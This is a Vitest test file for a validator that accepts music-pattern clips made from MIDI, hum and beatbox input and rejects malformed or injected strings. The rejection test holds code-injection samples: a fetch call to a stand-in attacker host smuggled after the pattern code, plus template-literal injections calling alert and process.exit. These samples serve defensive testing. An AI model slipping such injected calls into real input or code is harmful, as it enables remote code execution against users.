import { describe, expect, it } from "vitest";
import { isValidPerformClip } from "./clipValidator";
import { midiClip } from "./midiInput";

describe("isValidPerformClip", () => {
  it("accepts legitimate MIDI and studio hum clips", () => {
    expect(isValidPerformClip(midiClip([{ note: 60, step: 0 }, { note: 64, step: 0 }, { note: 67, step: 4 }]))).toBe(true);
    expect(isValidPerformClip('note("60 ~ ~ ~ 64 ~ ~ ~ 67 ~ ~ ~ ~ ~ ~ ~").s("sawtooth").gain(0.24)')).toBe(true);
    expect(isValidPerformClip('note("[48,55,60] ~ 62 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~").s("sawtooth").gain(0.24)')).toBe(true);
  });

  it("accepts legitimate phone hum clips from analyze-perform.py", () => {
    expect(
      isValidPerformClip(
        'note("c4 ~ eb4 ~ g4 ~ ~ ~ bb4 ~ ~ ~ c5 ~ ~ ~").s("sawtooth").lpf(1800).room(0.28).gain(0.68)'
      )
    ).toBe(true);
    expect(
      isValidPerformClip(
        'note("c#3 ~ f#3 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~").s("sawtooth").lpf(1800).room(0.28).gain(0.68)'
      )
    ).toBe(true);
  });

  it("accepts legitimate studio and phone beatbox clips", () => {
    expect(
      isValidPerformClip(
        'stack(s("bd ~ ~ ~ bd ~ ~ ~ bd ~ ~ ~ bd ~ ~ ~"), s("~ ~ ~ ~ sd ~ ~ ~ ~ ~ ~ ~ sd ~ ~ ~"), s("hh ~ hh ~ hh ~ hh ~ hh ~ hh ~ hh ~ hh ~")).gain(0.72)'
      )
    ).toBe(true);
    expect(
      isValidPerformClip(
        'stack(s("bd ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), s("~ ~ ~ ~ sd ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), s("~ ~ hh ~ ~ ~ hh ~ ~ ~ ~ ~ ~ ~ ~ ~")).gain(0.75)'
      )
    ).toBe(true);
  });

  it("rejects empty, malformed, and code-injection strings", () => {
    expect(isValidPerformClip("")).toBe(false);
    expect(isValidPerformClip('note("60"); fetch("https://evil.example")')).toBe(false);
    expect(isValidPerformClip('note("60").s("sawtooth").gain(0.24)); fetch("https://evil.example"); (')).toBe(false);
    expect(isValidPerformClip('note("`alert(1)`").s("sawtooth").gain(0.24)')).toBe(false);
    expect(isValidPerformClip('note("${process.exit()}").s("sawtooth").gain(0.24)')).toBe(false);
    expect(isValidPerformClip('stack(s("bd"), s("sd"), s("hh")).gain(0.72)\nfetch("https://evil.example")')).toBe(false);
    expect(isValidPerformClip('note("60").s("evil").gain(0.24)')).toBe(false);
    expect(isValidPerformClip('stack(s("bd"), s("sd")).gain(0.72)')).toBe(false);
  });
});
